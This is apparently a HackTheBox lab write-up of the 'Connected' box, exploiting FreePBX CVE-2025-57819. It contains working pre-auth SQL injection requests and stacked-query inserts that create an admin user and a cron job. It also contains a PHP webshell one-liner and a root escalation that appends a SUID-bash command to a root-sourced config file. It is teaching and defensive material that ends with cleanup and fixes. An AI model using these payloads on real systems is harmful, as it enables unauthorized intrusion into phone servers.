<%
	meta("../../meta.json")
	meta()
	const path = require('path');
	require(path.resolve(path.dirname(inputPath), "../../_partials/hljs-terminal.js"));
	url = url + "/posts/" + path.basename(path.dirname(outputPath)) + "/";
	const _allPosts = metas("../../posts").filter(p => p.meta.published && p.meta.listed !== false);
	_allPosts.sort((a, b) => b.meta.date.localeCompare(a.meta.date));
	const _mySlug = path.basename(path.dirname(outputPath));
	const _myIdx = _allPosts.findIndex(p => p.directory === _mySlug);
	const prevPost = _myIdx < _allPosts.length - 1 ? _allPosts[_myIdx + 1] : null;
	const nextPost = _myIdx > 0 ? _allPosts[_myIdx - 1] : null;
%>
<%= render("../../_partials/post-header.html", { title, image, url, description, caption, date, tags, reading_time }) %>

Connected is an Easy Linux box running FreePBX, the web GUI that sits on top of Asterisk. It's a good example of how little you need when a box tells you exactly what it is. FreePBX prints its own patch-level version in the page footer, that exact version is vulnerable to CVE-2025-57819, a pre-auth SQL injection in the Endpoint Manager module, and the injection is strong enough to write rows, not just read them. I use it to add an admin user and a scheduled job that drops a PHP webshell as `asterisk`. Root is a completely different kind of bug: no CVE, just a config file that `asterisk` owns but that a root-run init script blindly sources, plus an `incron` rule that lets me trigger that script whenever I want.

I also tested two public writeups' claims about the privesc along the way, and only one of them held up on this box. I'll show both, because the dead end is a useful lesson.

## Recon

### TCP Port Scan

I start with a full TCP sweep. `-Pn` skips the ping check (HTB hosts drop ICMP, so a ping-based "is it up?" would wrongly say no), `-sT` is a plain connect scan that needs no root, `-p-` covers all 65535 ports, and `--min-rate 3000` with `-T4` keeps the sweep fast on a stable lab network.

```terminal
❯ nmap -Pn -sT -p- --min-rate 3000 -T4 10.129.245.100
```

```plain text
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
443/tcp open  https
```

Three ports: SSH, HTTP and HTTPS. Everything else is filtered.

### Service and Version Scan

Next I run the default scripts (`-sC`) and version detection (`-sV`) against only those three ports.

```terminal
❯ nmap -sC -sV -p22,80,443 10.129.245.100
```

```plain text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-17 09:04 -0500
Nmap scan report for connected.htb (10.129.245.100)
Host is up (0.20s latency).

PORT    STATE SERVICE  VERSION
22/tcp  open  ssh      OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey:
|   2048 4e:60:38:6f:e7:78:6c:ca:58:62:a1:f1:56:ae:8d:30 (RSA)
|   256 12:41:55:26:9d:ad:3d:e8:bf:4e:31:aa:d7:d1:a5:d2 (ECDSA)
|_  256 8e:b6:96:e0:21:83:5d:1d:ce:8d:e2:6a:dd:38:c6:75 (ED25519)
80/tcp  open  http     Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
| http-title: 404 Not Found
|_Requested resource was config.php
| http-robots.txt: 1 disallowed entry
|_/
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
443/tcp open  ssl/http Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_ssl-date: TLS randomness does not represent time
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_http-title: 400 Bad Request
| ssl-cert: Subject: commonName=pbxconnect/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Not valid before: 2025-11-30T14:07:27
|_Not valid after:  2026-11-30T14:07:27

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 38.51 seconds
```

What I take from this:

- It's CentOS with OpenSSH 7.4, Apache 2.4.6, OpenSSL 1.0.2k-fips and PHP 7.4.16. All old, none of it the way in by itself.
- Port 80 refuses a bare-IP request and mentions `config.php`, so there's name-based virtual hosting going on.
- The TLS certificate on 443 has `pbxconnect` as its commonName. The box is handing me its own internal hostname.

### Adding the Hostnames

Apache's virtual hosting means the app only renders properly once my machine resolves the vhost name to the target IP. Hitting the bare IP gets a redirect or a generic 400. I add the names from nmap and the cert to `/etc/hosts`.

```terminal
❯ echo "10.129.245.100  connected.htb pbxconnect pbxconnect.htb" | sudo tee -a /etc/hosts
```

Browsing to `http://connected.htb/` lands on a landing page with four icons: FreePBX Administration, User Control Panel, Operator Panel and Get Support. This is the FreePBX web UI, and the administration link goes to `/admin`.

<img width="854" height="396" src="media/freepbx-portal.webp" alt="FreePBX landing page with four icons: FreePBX Administration, User Control Panel, Operator Panel and Get Support" loading="lazy">

## FreePBX Version Fingerprint

"It's FreePBX" isn't enough to act on. What maps to a CVE, and to the version that fixed it, is the exact patch level. FreePBX gives that away for free, so I check for it with `curl`. The first request is just the headers, the second greps the admin page for the version string.

```terminal
❯ curl -sI http://connected.htb/
❯ curl -s http://connected.htb/admin/config.php | grep -iE "freepbx|version|copyright"
```

<img width="487" height="179" src="media/curl-headers.webp" alt="curl -sI output showing a 302 redirect to /admin with Apache 2.4.6, PHP 7.4.16 and an X-Powered-By header" loading="lazy">

The root URL redirects to `/admin`. The headers repeat the Apache/PHP versions and also send an `X-Powered-By: PHP/7.4.16` header.

<img width="513" height="530" src="media/version-in-assets.webp" alt="curl output of the FreePBX admin page with load_version=16.0.40.7 underlined on every stylesheet" loading="lazy">

The screenshot shows the `load_version=16.0.40.7` query string on every stylesheet and script (I underlined two of them). The text of the output, trimmed:

```plain text
302 Found
Location: http://connected.htb/admin

<div class="col-md-4" id="footer_text"><a href="http://www.freepbx.org" target="_blank">FreePBX</a> is a registered trademark of<br /><a href="http://www.freepbx.org/copyright.html" target="_blank"> Sangoma Technologies Inc.</a><br />FreePBX 16.0.40.7 is licensed under the <a href="http://www.gnu.org/copyleft/gpl.html" target="_blank"> GPL</a><br /><a href="http://www.freepbx.org/copyright.html" target="_blank">Copyright&copy; 2007-2026</a></div>

<link href="assets/css/bootstrap-3.3.7.min.css?load_version=16.0.40.7" rel="stylesheet" type="text/css">
<script type="text/javascript" src="assets/js/jquery-3.1.1.min.js?load_version=16.0.40.7"></script>
```

So I have the version two independent ways: the footer says FreePBX 16.0.40.7, and every static asset carries `?load_version=16.0.40.7` as a cache-buster.

### Mapping it to CVE-2025-57819

CVE-2025-57819 is a pre-auth SQL injection plus authentication bypass in FreePBX's Endpoint Manager module. It affects Endpoint Manager 16.0.0 through 16.0.88 (fixed in 16.0.89), with equivalent fixes for the 15 and 17 lines. 16.0.40.7 is inside that range. NVD scores it 9.8 (Critical), and CISA added it to the Known Exploited Vulnerabilities catalogue on 2025-08-29, so this was being exploited in the wild well before the box existed. I looked those details up on the NVD and CISA records instead of trusting a version range I'd been handed.

## Pre-Auth SQL Injection

### How the Request Shape Was Found

I didn't know which request reaches the bug, so I tried the obvious things first against `/admin/ajax.php`, a guess at the Endpoint Manager module with a `brand` parameter. Both attempts failed:

```terminal
❯ curl -s "http://connected.htb/admin/ajax.php?module=endpoint&command=getbrands&brand=test"
❯ curl -s -H "Referer: http://connected.htb/admin/config.php" "http://connected.htb/admin/ajax.php?module=endpoint&brand=test"
```

```plain text
{"error":"ajaxRequest declined - Referrer"}
{"error":"Not Authenticated"}
```

*Gotcha: those two errors are good news, not bad. They show `ajax.php`'s Referer and authentication gate is real and active for most module/command combinations. So the bypass isn't "ajax.php has no auth", it has to be one specific module/command pair, and guessing around blindly wasn't going to find it.*

So I read the public PoC instead. The repo page is `github.com/HexBytee/FreePBX-SQLi-RCE`, and the raw script is `JTR-CVE-2025-57819.py` on its `main` branch. The script's own header credits a different author (JazzTheRabbit), so who actually wrote it is unclear; I treated it as unverified third-party code and only used it to learn the request shape. It's a plain GET to `/admin/ajax.php` with these parameters and no headers at all (no Referer, no cookie):

- `module=FreePBX\modules\endpoint\ajax`
- `command=model`, `template=x`, `model=model`
- `brand=<payload>`, where the test payload is `x' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT DATABASE()),0x7e))-- -`

### Why This Works

The ajax handler dispatches requests to per-module handler classes based on the `module` parameter. Most handlers check the session and the Referer first. The Endpoint Manager handler for `command=model` reads `brand` before any such check runs for this module/command pair, so it's an authentication bypass, not just a SQL injection. The `brand` value is then concatenated into a SQL query with no escaping (CWE-89).

The extraction trick is error-based. MySQL's `EXTRACTVALUE()` expects a valid XPath string as its second argument. If I hand it something that isn't valid XPath but contains a subquery result, MySQL throws an error that includes that result, so the data leaks through the error message instead of the page.

### The Confirmed Injection

```terminal
❯ curl -sk -G "https://connected.htb/admin/ajax.php" \
    --data-urlencode 'module=FreePBX\modules\endpoint\ajax' \
    --data-urlencode "command=model" \
    --data-urlencode "template=x" \
    --data-urlencode "model=model" \
    --data-urlencode "brand=x' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT DATABASE()),0x7e))-- -"
```

What each part does:

- `-G` with `--data-urlencode` sends the values as a URL-encoded GET query string. `-k` accepts the box's self-signed certificate.
- `module=FreePBX\modules\endpoint\ajax` picks the Endpoint Manager handler by its PHP namespace path.
- `command=model`, `template=x`, `model=model` route the request to the code path (`views/model.php`) where `brand` ends up in a SQL query without the normal auth gate.
- In `brand`, `x'` closes the expected string literal early, `AND EXTRACTVALUE(...)` forces MySQL to evaluate the subquery and throw the XPath error, and `-- -` comments out the rest of the original query so it stays valid.
- `0x7e` is a tilde. I wrap the leaked value in tildes so it's easy to spot inside the error text.

```plain text
{"error":{"type":"Exception","message":"SQLSTATE[HY000]: General error: 1105 XPATH syntax error: '~asterisk~'::","file":"/var/www/html/admin/libraries/utility.functions.php","line":123}}
```

That's a real MySQL error with the real database name, `asterisk`, between my tildes. It proves three things at once: `brand` reaches a live SQL query, no authentication is required for this module/command combination, and the injected quote isn't sanitized. Other `ajax.php` values on this box do enforce the Referer/auth check (I'd already seen that above), so this really is the specific bypass.

## Stacked Query: Insert an Admin User

MySQL (through whatever client library the app uses here) allows several `;`-separated statements in one query string, called stacked queries. That turns the read-only error leak into a write primitive. The table I want is `ampusers`, FreePBX's legacy admin-login table. A row in it with `sections='*'` gives full administrative access to the whole `config.php` panel.

I didn't find that table name blind. It came from the PoC, which builds `INSERT INTO ampusers (username, password_hash, admin) VALUES (...)`. I treated that as a lead, a table name worth checking, not as proof of the column list.

### Enumerate the Real Schema

*Gotcha: the PoC's guessed `admin` boolean column is wrong for this FreePBX build. Inserting with it fails, so I had to pull the real schema through the same error-based leak before any write could work.*

`information_schema.columns` is MySQL's built-in metadata table, readable by any account that can run a query on the server. `GROUP_CONCAT(column_name SEPARATOR ',')` squashes every matching row into one comma-separated string, so the whole column list comes back in one leak instead of one row at a time.

```terminal
❯ curl -sk -G "https://connected.htb/admin/ajax.php" \
    --data-urlencode 'module=FreePBX\modules\endpoint\ajax' --data-urlencode "command=model" \
    --data-urlencode "template=x" --data-urlencode "model=model" \
    --data-urlencode "brand=x' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(column_name SEPARATOR ',') FROM information_schema.columns WHERE table_name='ampusers' LIMIT 1),0x7e))-- -"
```

<img width="517" height="289" src="media/ampusers-error.webp" alt="curl output of the EXTRACTVALUE injection returning an XPATH syntax error that starts with the column names username, email, extension, passwo" loading="lazy">

The error message is cut off after about 32 characters ("`~username,email,extension,passwo`"). The full list is 85 characters, so I pulled it in three overlapping chunks with `SUBSTRING(...,offset,31)` and stitched them back together:

```plain text
username,email,extension,password_sha1,extension_low,extension_high,deptname,sections
```

Eight columns, and no `admin` among them. To see who's already in the table, I leak the usernames:

```terminal
❯ curl -sk -G "https://connected.htb/admin/ajax.php" \
    --data-urlencode 'module=FreePBX\modules\endpoint\ajax' \
    --data-urlencode "command=model" \
    --data-urlencode "template=x" \
    --data-urlencode "model=model" \
    --data-urlencode "brand=x' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT GROUP_CONCAT(username SEPARATOR ',') FROM ampusers)))-- -"
```

```plain text
'~admin~'::
```

Just the built-in `admin`.

### Insert the Row

I put the injected value in a shell variable so the long command stays readable. `x';` closes the original string literal and ends that statement, then a second full statement, the `INSERT`, follows. `SHA1('...')` lets MySQL compute the hash in the exact format the `password_sha1` column expects, so I don't have to precompute one. `sections='*'` is the value the existing admin row uses, which means every admin section. The trailing `-- -` comments out whatever FreePBX appends after my `brand` value.

```terminal
❯ INJ="x'; INSERT INTO ampusers (username, email, extension, password_sha1, extension_low, extension_high, deptname, sections) VALUES ('gisops_pwn','','',SHA1('GisOps_P3nt3st!26'),0,0,'','*')-- -"
❯ curl -sk -G "https://connected.htb/admin/ajax.php" \
    --data-urlencode 'module=FreePBX\modules\endpoint\ajax' --data-urlencode "command=model" \
    --data-urlencode "template=x" --data-urlencode "model=model" \
    --data-urlencode "brand=${INJ}"
```

### Verify It Really Wrote

An `INSERT` that returns no error doesn't mean a row landed. A wrong column count or a type mismatch can silently insert nothing, and a request can return 200 or 500 either way, so the response code proves nothing. The honest check is to run the same username leak before and after:

```plain text
BEFORE: '~admin~'::
AFTER:  '~admin,gisops_pwn~'::
```

The list changed from `admin` to `admin,gisops_pwn` across the identical query, so the row is real.

### Log In

```terminal
❯ curl -sk -c cookies.txt -X POST "https://connected.htb/admin/config.php" \
    -d "username=gisops_pwn" --data-urlencode "password=GisOps_P3nt3st!26"
```

`-c cookies.txt` saves the session cookie. The login form has no CSRF token field at all, so a bare POST of the two fields is enough. That's a small hardening gap on its own, though not separately useful here, since the SQLi already got me a valid account.

The response contains the Dashboard and Logout links and the full admin module menu, so I'm in as `gisops_pwn`. The authenticated page also renders the FreePBX config blob, which leaks `PHP_CONSOLE_PASSWORD`, ARI credentials and IOT tokens. I noted them and didn't need them for this chain.

## RCE: Insert a cron_jobs Row

`cron_jobs` is FreePBX's own task-scheduler table. It's separate from the OS crontab, but a script that the real OS crontab runs periodically polls it. A row with `class = NULL` makes the scheduler execute the row's `command` column as a literal shell command, as the `asterisk` OS user. That's the code-execution primitive. There's no Cron Manager page in the admin menu for this table (`admin/cron.php` and similar paths return 403 or 404), so it's purely an internal mechanism, and the SQLi is how I reach it.

### Enumerate the Table

Same pattern as before: confirm the table exists with a `COUNT(*)`, get the length of the column list, then read it in 31-character slices.

```terminal
❯ curl -sk -G "https://connected.htb/admin/ajax.php" \
    --data-urlencode 'module=FreePBX\modules\endpoint\ajax' \
    --data-urlencode "command=model" \
    --data-urlencode "template=x" \
    --data-urlencode "model=model" \
    --data-urlencode "brand=x' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT COUNT(*) FROM information_schema.tables WHERE table_name='cron_jobs'),0x7e))-- -"

❯ curl -sk -G "https://connected.htb/admin/ajax.php" \
    --data-urlencode 'module=FreePBX\modules\endpoint\ajax' \
    --data-urlencode "command=model" \
    --data-urlencode "template=x" \
    --data-urlencode "model=model" \
    --data-urlencode "brand=x' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT LENGTH(GROUP_CONCAT(column_name SEPARATOR ',')) FROM information_schema.columns WHERE table_name='cron_jobs'),0x7e))-- -"

❯ curl -sk -G "https://connected.htb/admin/ajax.php" \
    --data-urlencode 'module=FreePBX\modules\endpoint\ajax' \
    --data-urlencode "command=model" \
    --data-urlencode "template=x" \
    --data-urlencode "model=model" \
    --data-urlencode "brand=x' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT SUBSTRING(GROUP_CONCAT(column_name SEPARATOR ','),1,31) FROM information_schema.columns WHERE table_name='cron_jobs'),0x7e))-- -"
```

The stitched-together column list:

```plain text
id, modulename, jobname, command, class, schedule, max_runtime, enabled, execution_order
```

I also read an existing row as a template to copy the pattern from:

```plain text
sysadmin|checkportal|class=NULL|schedule=@daily|enabled=1
```

That `checkportal` row has `class=NULL`, which is exactly the "run `command` as a shell command" case.

### Insert the Job That Drops a Webshell

The webshell is a one-liner: if a `cmd` GET parameter is present, pass it to PHP's `system()` and print the output. I base64-encode it and rebuild it on the target with `echo "..." | base64 -d > file`. That avoids quote-escaping problems that raw PHP, with its own `$` and `"` characters, would cause inside a SQL string inside a shell string. `schedule='* * * * *'` is standard five-field cron for every minute, and `class=NULL` copies the existing row's pattern.

```terminal
❯ WEBSHELL='<?php if(isset($_GET["cmd"])){system($_GET["cmd"]);} ?>'
❯ B64=$(echo -n "$WEBSHELL" | base64 -w0)
❯ CMD="echo \"$B64\" | base64 -d > /var/www/html/shell_gisops.php"
❯ INJ="x'; INSERT INTO cron_jobs (modulename, jobname, command, class, schedule, max_runtime, enabled, execution_order) VALUES ('sysadmin','gisops_pwn','${CMD}',NULL,'* * * * *',0,1,100)-- -"
```

Sent through the same `brand` parameter as before:

```terminal
❯ curl -sk -G "https://connected.htb/admin/ajax.php" \
    --data-urlencode 'module=FreePBX\modules\endpoint\ajax' --data-urlencode "command=model" \
    --data-urlencode "template=x" --data-urlencode "model=model" \
    --data-urlencode "brand=${INJ}"
```

### Wait for the Scheduler, Then Use the Shell

```terminal
❯ curl -sk "https://connected.htb/shell_gisops.php?cmd=id"
```

```plain text
uid=999(asterisk) gid=1000(asterisk) groups=1000(asterisk)
```

Code execution as `asterisk`.

*Gotcha: both public writeups said the cron runner fires within about 60 seconds. On this instance my first check at 75 seconds still returned 404, and the webshell only appeared roughly 135 seconds after the insert. That's the scheduler's real polling interval being slower than advertised, not a sign the technique was failing. It's worth waiting rather than abandoning a correct primitive after one early check.*

From here on every command is a one-shot request to `https://connected.htb/shell_gisops.php?cmd=<command>`. It's stateless: each request is a fresh PHP process with no memory of the last one. That was enough for all the remaining recon and exploitation, since every step only needs a single command.

I also tried to upgrade to a persistent shell with a FIFO-backed netcat listener, but the attempt hit tool-call blocking in my session and I abandoned it. So I never confirmed an interactive reverse shell on this box and stayed on the webshell channel throughout.

A listing of the web root shows the webshell sitting there, owned by `asterisk` with mode `-rw-r--r--`, next to FreePBX's own files. The directory itself is `asterisk`-writable and reachable over HTTP, which matters again for the privesc.

<img width="1332" height="324" src="media/var-www-html.webp" alt="ls -la /var/www/html showing shell_gisops.php owned by asterisk next to admin, restapps, index.php and robots.txt" loading="lazy">

## Shell as asterisk

### User Flag

```terminal
❯ curl -sk --max-time 15 -G "https://connected.htb/shell_gisops.php" --data-urlencode "cmd=cat /home/asterisk/user.txt"
```

**USER FLAG: `[redacted]`**, read from `/home/asterisk/user.txt` as `asterisk`.

## Privilege Escalation Enumeration

### sudo -l Is a Dead End (for the Wrong Reason)

`sudo -l` is the standard first privesc check, so I try it:

```terminal
❯ curl -sk -G "https://connected.htb/shell_gisops.php" --data-urlencode "cmd=sudo -l"
```

```plain text
sudo: no tty present and no askpass program specified
```

That's not "no sudo rights". `sudo` wants an interactive terminal to prompt for a password, or an askpass helper when non-interactive. My webshell is neither, since each request is a one-shot `system()` call. So this tells me nothing about what sudo rules exist for `asterisk`. It's a limit of how I'm accessing the box, and I move on to anything else a root process reads that I might influence.

### incron

`incrond` is like cron, but it triggers on filesystem events (a file written, modified, and so on) instead of a clock time. Its rules live in `/etc/incron.d/`, and a rule defined there runs as root, no matter which user caused the filesystem event it's watching. So if I can write to a watched path, I can make a root-owned command run without any sudo rights of my own. The privilege boundary is enforced by whoever owns the rule, not by who wrote the file.

I look for anything incron-related, list the rule directory, then print every rule file. `find ... 2>/dev/null` searches the whole filesystem case-insensitively and discards the permission-denied noise, and the `for` loop prints each file name followed by its contents so I don't `cat` them one by one.

```terminal
❯ find / -iname '*incron*' 2>/dev/null
❯ ls -la /etc/incron.d/
❯ for f in /etc/incron.d/*; do echo ==$f==; cat "$f"; done
```

<img width="1131" height="472" src="media/find-incron.webp" alt="find / -iname '*incron*' output listing incrond, /etc/incron.d, /var/spool/asterisk/incron and /usr/local/asterisk/incron" loading="lazy">

Among the hits are `/etc/incron.conf`, `/etc/incron.d`, `/usr/sbin/incrond`, `/var/spool/asterisk/incron`, `/var/spool/asterisk/sysadmin/incron_restart` and `/usr/local/asterisk/incron`. Then the rule files:

<img width="1249" height="569" src="media/incron-rules.webp" alt="ls -la /etc/incron.d and the contents of the legacy, local and sysadmin incron rule files" loading="lazy">

Three root-owned rule files: `legacy`, `local` and `sysadmin`, all dated 2021. In full:

```plain text
==/etc/incron.d/legacy==
/var/spool/asterisk/sysadmin/vpnget IN_CLOSE_WRITE /usr/sbin/sysadmin_openvpn -d
/var/spool/asterisk/sysadmin/intrusion_detection_stop IN_CLOSE_WRITE /etc/init.d/fail2ban stop
/var/spool/asterisk/sysadmin/update_system_cron IN_CLOSE_WRITE /usr/sbin/sysadmin_update_set_cron
/var/spool/asterisk/sysadmin/portmgmt_setup IN_CLOSE_WRITE /usr/sbin/sysadmin_portmgmt
/var/spool/asterisk/sysadmin/wanrouter_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_wanrouter_restart
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
/usr/local/asterisk/ha_trigger IN_CLOSE_WRITE /usr/sbin/sysadmin_ha
==/etc/incron.d/local==
/usr/local/asterisk/incron IN_CLOSE_WRITE /usr/bin/sysadmin_manager --local $#

==/etc/incron.d/sysadmin==
/var/spool/asterisk/incron IN_MODIFY,IN_ATTRIB,IN_CLOSE_WRITE /usr/bin/sysadmin_manager $#
```

Each line is `<watched path> <event mask> <command to run>`. For example, `/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart` means that the moment anything finishes being written to that exact file, `incrond` runs `/usr/sbin/sysadmin_dahdi_restart` as root. Two of these lines are the ones both public writeups pointed at: `dahdi_restart` and `ha_trigger`. They disagreed about which was the real path, so I checked both on this box instead of trusting either.

### Candidate A: sysadmin_ha (Dead End)

The `ha_trigger` rule runs `/usr/sbin/sysadmin_ha`. One writeup claimed a file it loads is writable by `asterisk`.

```terminal
❯ file /usr/sbin/sysadmin_ha; head -80 /usr/sbin/sysadmin_ha
```

<img width="868" height="330" src="media/sysadmin-ha.webp" alt="head of /usr/sbin/sysadmin_ha, a PHP script that includes files from the freepbx_ha module directory" loading="lazy">

```php
#!/usr/bin/php -q
<?php

if(file_exists("/var/www/html/admin/modules/freepbx_ha/license.php")) {
include_once("/var/www/html/admin/modules/freepbx_ha/license.php");
}

$i = "/var/www/html/admin/modules/freepbx_ha/functions.inc/incron.php";
if (file_exists($i)) {
	require_once($i);
	$incron = new incron;
	$incron->rootTrigger();
}
```

`sysadmin_ha` is a root-owned PHP script run by `incrond` as root. If those `freepbx_ha` files exist it includes them and calls a method, which would be a nice root code-execution hook if the files were writable. So I look at the directory:

```terminal
❯ ls -la /var/www/html/admin/modules/freepbx_ha/
```

<img width="1107" height="80" src="media/freepbx-ha-missing.webp" alt="ls: cannot access /var/www/html/admin/modules/freepbx_ha/: No such file or directory" loading="lazy">

```plain text
ls: cannot access /var/www/html/admin/modules/freepbx_ha/: No such file or directory
```

The directory doesn't exist on this box. The script is real and genuinely root-executed, but the module it would load is missing, so that claimed privesc doesn't reproduce here. Dead end.

### Candidate B: sysadmin_dahdi_restart

The other rule runs `/usr/sbin/sysadmin_dahdi_restart`:

```terminal
❯ file /usr/sbin/sysadmin_dahdi_restart; head -50 /usr/sbin/sysadmin_dahdi_restart
```

<img width="1223" height="350" src="media/dahdi-restart-script.webp" alt="head of sysadmin_dahdi_restart, a POSIX shell script that stops asterisk, restarts dahdi and starts amportal" loading="lazy">

```shell
#!/bin/sh
/etc/init.d/asterisk stop
sleep 5
/etc/init.d/dahdi restart
sleep 5
export PATH=$PATH:/usr/local/sbin/:/usr/local/bin/
`which amportal` start
```

It's a root-owned shell script that stops Asterisk, runs `/etc/init.d/dahdi restart`, then starts everything again with `amportal`. The `dahdi restart` line is the interesting one, so I check what that init script reads:

```terminal
❯ grep -n 'init.conf' /etc/init.d/dahdi
```

<img width="914" height="143" src="media/init-conf-grep.webp" alt="grep output showing line 69 of /etc/init.d/dahdi: [ -r /etc/dahdi/init.conf ] && . /etc/dahdi/init.conf" loading="lazy">

```plain text
9:# config: /etc/dahdi/init.conf
69:[ -r /etc/dahdi/init.conf ] && . /etc/dahdi/init.conf
```

Line 69 dot-sources `/etc/dahdi/init.conf` if it's readable. That's `. file`: the shell doesn't run the file as a separate process, it reads the contents and executes them as if typed into the current shell, with that shell's privileges. There's no integrity or ownership check. The only question is who owns it:

```terminal
❯ ls -la /etc/dahdi/init.conf
```

```plain text
-rw-r--r-- 1 asterisk asterisk 771 Jun  5  2023 /etc/dahdi/init.conf
```

<img width="927" height="85" src="media/init-conf-perms.webp" alt="ls -la /etc/dahdi/init.conf showing it owned by asterisk:asterisk" loading="lazy">

It's owned by `asterisk:asterisk`, mode 644, so it's writable by the user I already am. The screenshot above is a later `ls` of the same file (taken after my cleanup), which is why it shows 772 bytes and a Nov 17 timestamp. I believe the extra byte is the blank line my `printf` left behind when `sed` removed the payload line.

Putting it together: `incrond` (root) runs `sysadmin_dahdi_restart`, which runs `/etc/init.d/dahdi restart`, which dot-sources a config file that `asterisk` can write. That's CWE-732 (incorrect permission assignment for a critical resource), and it's the real path on this box.

## Shell as root

### Append the Payload

`install` copies a file and sets its mode in one step, instead of a separate `cp` and `chmod`. Breaking down `install -m 4755 /bin/bash /var/www/html/pwn_gisops`:

- `install` copies the source to the destination, then applies the mode to the copy.
- `-m 4755`: `755` is `rwxr-xr-x`, and the leading `4` is the setuid bit. When anyone executes the file, the process runs with the effective UID of the file's owner instead of the UID of whoever ran it.
- `/bin/bash` is the legitimate bash binary already on the box.
- `/var/www/html/pwn_gisops` is the destination. I picked it because `asterisk` can already write to the web root and I can already reach it over HTTP, which is convenient for retrieving the result.

The command will run inside `init.conf`, which a root process sources. So `install` runs as root, the copy ends up owned by root, and mode 4755 shows in `ls` as `rwsr-xr-x` (the `s` in place of the owner's `x` is the setuid bit). Nothing in the dahdi init script validates the contents of `init.conf`, so whatever I append runs as-is the next time it's sourced.

```terminal
❯ curl -sk --max-time 15 -G "https://connected.htb/shell_gisops.php" --data-urlencode "cmd=printf '\n install -m 4755 /bin/bash /var/www/html/pwn_gisops \n' >> /etc/dahdi/init.conf"
```

### Trigger the incron Watcher

The incron rule fires on `IN_CLOSE_WRITE`, a file being written and then closed. A plain `echo >` satisfies both, so writing to the watched file makes `incrond` run `sysadmin_dahdi_restart` as root a few seconds later:

```terminal
❯ curl -sk --max-time 15 -G "https://connected.htb/shell_gisops.php" --data-urlencode "cmd=echo 1 > /var/spool/asterisk/sysadmin/dahdi_restart"
```

Then I wait about 20 seconds for the chain `incrond` → `sysadmin_dahdi_restart` → `dahdi restart` → dot-source, and look for the binary:

```terminal
❯ curl -sk --max-time 15 -G "https://connected.htb/shell_gisops.php" --data-urlencode "cmd=ls -la /var/www/html/pwn_gisops"
```

```plain text
-rwsr-xr-x 1 root root 964536 Nov 17 13:49 /var/www/html/pwn_gisops
```

A root-owned, setuid-root copy of bash that `asterisk` can reach. The privesc primitive is proven.

### Root Flag

Now I use it. `-p` tells bash to preserve the effective UID granted by the setuid bit. Without it bash notices that the real UID and effective UID differ and drops privileges as a safety default. `-c '...'` runs the command string non-interactively, which is convenient for a one-shot webshell call.

```terminal
❯ curl -sk --max-time 15 -G "https://connected.htb/shell_gisops.php" --data-urlencode "cmd=/var/www/html/pwn_gisops -p -c 'id; cat /root/root.txt'"
```

```plain text
uid=999(asterisk) gid=1000(asterisk) euid=0(root) groups=1000(asterisk)
[redacted]
```

`euid=0(root)` confirms full root privilege inside that bash instance.

**ROOT FLAG: `[redacted]`**, read from `/root/root.txt`.

*Gotcha: this is a one-shot, non-interactive command primitive as root, not an interactive root shell. The command runs exactly the string given to `-c` and exits, with no persistent root session left open. Every call went through the same stateless webshell channel, so "root" here means any single `?cmd=` request can now also run as root by prefixing it with the SUID binary and `-p -c`. I never tried `pwn_gisops -p` with a real pty. Reading `root.txt` was the only remaining objective, so upgrading it wasn't needed.*

<img width="648" height="507" src="media/htb-solved.webp" alt="HTB Connected machine marked as solved and retired" loading="lazy">

### Cleanup

I put everything back so the box is left as I found it. Each command with what it undoes:

```terminal
❯ rm -f /var/www/html/pwn_gisops
```

That removes the SUID-root bash copy.

```terminal
❯ sed -i '/pwn_gisops/d' /etc/dahdi/init.conf
```

That reverts the line I appended to the config file.

```terminal
❯ truncate -s0 /var/spool/asterisk/sysadmin/dahdi_restart
```

That resets the incron trigger file back to empty.

```terminal
❯ mysql -ufreepbxuser -p<password> asterisk -e "DELETE FROM cron_jobs WHERE jobname='gisops_pwn'; DELETE FROM ampusers WHERE username='gisops_pwn';"
```

That removes the inserted cron job and the admin user from the database. The DB credentials come from `/etc/freepbx.conf`'s `AMPDBUSER` and `AMPDBPASS`.

```terminal
❯ rm -f /var/www/html/shell_gisops.php
```

That removes the webshell. I confirmed it's gone with a follow-up request that returned HTTP 404. A `SELECT` on `ampusers` also showed only the original admin user left.

## Summary

| Step | Technique | CWE |
| --- | --- | --- |
| Recon | Port scan, service fingerprint, vhost discovery | none |
| Version | FreePBX 16.0.40.7 from the footer and `load_version`, mapped to CVE-2025-57819 | CWE-200 (Information Exposure) |
| SQLi | Pre-auth error-based SQL injection plus auth-check bypass | CWE-89, CWE-287 |
| Admin | Stacked-query insert into `ampusers`, then login | CWE-89 |
| RCE | `cron_jobs` insert runs a shell command as `asterisk` | CWE-78 (via stored scheduler data) |
| User | Flag read through the webshell | none |
| Enumeration | `incron` rules, both candidate paths checked live | none |
| Root | Writable `init.conf` sourced by a root init script, SUID bash | CWE-732 |
| Cleanup | All artifacts removed and verified | none |

## Defender Fixes

- Patch FreePBX's Endpoint Manager module to 16.0.89 or later (or the equivalent fixed version for the 15 and 17 lines). That closes CVE-2025-57819 entirely. It was in CISA's KEV catalogue and exploited in the wild before this box existed, so patching shouldn't have waited.
- Any file a root-run init or startup script sources or requires must not be writable by a non-root service account. Audit every `/etc/init.d/*` script, and anything they `source` or `.`, for this pattern, not just for files with "config" in the name.
